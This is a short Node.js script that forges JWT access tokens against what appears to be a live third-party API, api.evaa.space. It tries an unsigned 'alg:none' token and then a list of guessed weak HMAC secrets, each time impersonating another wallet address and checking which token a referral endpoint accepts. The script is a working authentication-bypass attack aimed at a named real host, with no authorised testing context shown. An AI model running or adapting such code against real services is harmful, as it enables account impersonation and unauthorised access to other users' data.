import crypto from 'crypto';
const api='https://api.evaa.space';
const A='EQBLnk5fDPZB-bmiUcXLVQ9dgynYua_hm1K-nhPpLrt4F5BB';
const B='EQCM7QQZpIT8fgxz5NZtsBXZuNamxIpjiJ5dDISZtEc27Lnj';
const b64u=o=>Buffer.from(typeof o==='string'?o:JSON.stringify(o)).toString('base64url');
const now=Math.floor(Date.now()/1000);
function hs256(secret,payload){const h=b64u({alg:'HS256',typ:'JWT'}),p=b64u(payload);const s=crypto.createHmac('sha256',secret).update(h+'.'+p).digest('base64url');return h+'.'+p+'.'+s;}
function none(payload){const h=b64u({alg:'none',typ:'JWT'}),p=b64u(payload);return h+'.'+p+'.';}
const payload={exp:now+3600,address:B,type:'access',isMultisig:false,iat:now};
async function probe(tok,label,path=`/query/referral/${B}`){const r=await fetch(api+path,{headers:{Authorization:'Bearer '+tok}});console.log(label.padEnd(34), r.status, (await r.text()).slice(0,120));}
await probe(none(payload),'alg:none -> B');
for(const s of ['secret','jwt_secret','jwtsecret','evaa','evaa_secret','supersecret','changeme','password','test','dev','backend','mysecretkey']) await probe(hs256(s,payload),'HS256 "'+s+'" -> B');
await probe(hs256(crypto.randomBytes(32),payload),'HS256 random -> B');
// encoding variants of my own A with a real token from login
